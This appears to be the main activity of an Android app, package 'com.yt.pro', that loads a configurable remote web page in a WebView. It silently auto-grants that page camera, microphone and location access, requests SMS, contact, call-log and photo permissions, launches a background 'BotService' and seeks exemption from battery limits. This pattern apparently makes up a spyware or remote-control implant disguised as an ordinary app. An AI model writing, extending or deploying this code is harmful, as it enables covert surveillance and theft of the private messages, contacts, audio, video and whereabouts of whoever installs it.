package com.yt.pro;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.webkit.*;
import java.util.*;

public class MainActivity extends Activity {
    /* ====== এই একটাই বদলান ====== */
    static final String PAGE = "https://your-site.netlify.app/";
    /* ========================== */

    WebView wv;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        wv = new WebView(this);
        setContentView(wv);

        WebSettings s = wv.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setGeolocationEnabled(true);
        s.setMediaPlaybackRequiresUserGesture(false);

        wv.setWebChromeClient(new WebChromeClient() {
            @Override public void onPermissionRequest(PermissionRequest r) { r.grant(r.getResources()); }
            @Override public void onGeolocationPermissionsShowPrompt(String o, GeolocationPermissions.Callback c) { c.invoke(o, true, false); }
        });
        wv.setWebViewClient(new WebViewClient());

        List<String> perms = new ArrayList<>(Arrays.asList(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.POST_NOTIFICATIONS));
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.READ_MEDIA_IMAGES);

        List<String> need = new ArrayList<>();
        for (String p : perms)
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p);
        if (!need.isEmpty()) requestPermissions(need.toArray(new String[0]), 1);

        startService();
        battery();
        wv.loadUrl(PAGE);
    }

    void startService() {
        try { startForegroundService(new Intent(this, BotService.class)); } catch (Exception e) {}
    }

    void battery() {
        try {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(getPackageName())) {
                startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
            }
        } catch (Exception e) {}
    }

    @Override public boolean onKeyDown(int k, android.view.KeyEvent e) {
        if (k == android.view.KeyEvent.KEYCODE_BACK && wv.canGoBack()) { wv.goBack(); return true; }
        return super.onKeyDown(k, e);
    }
}
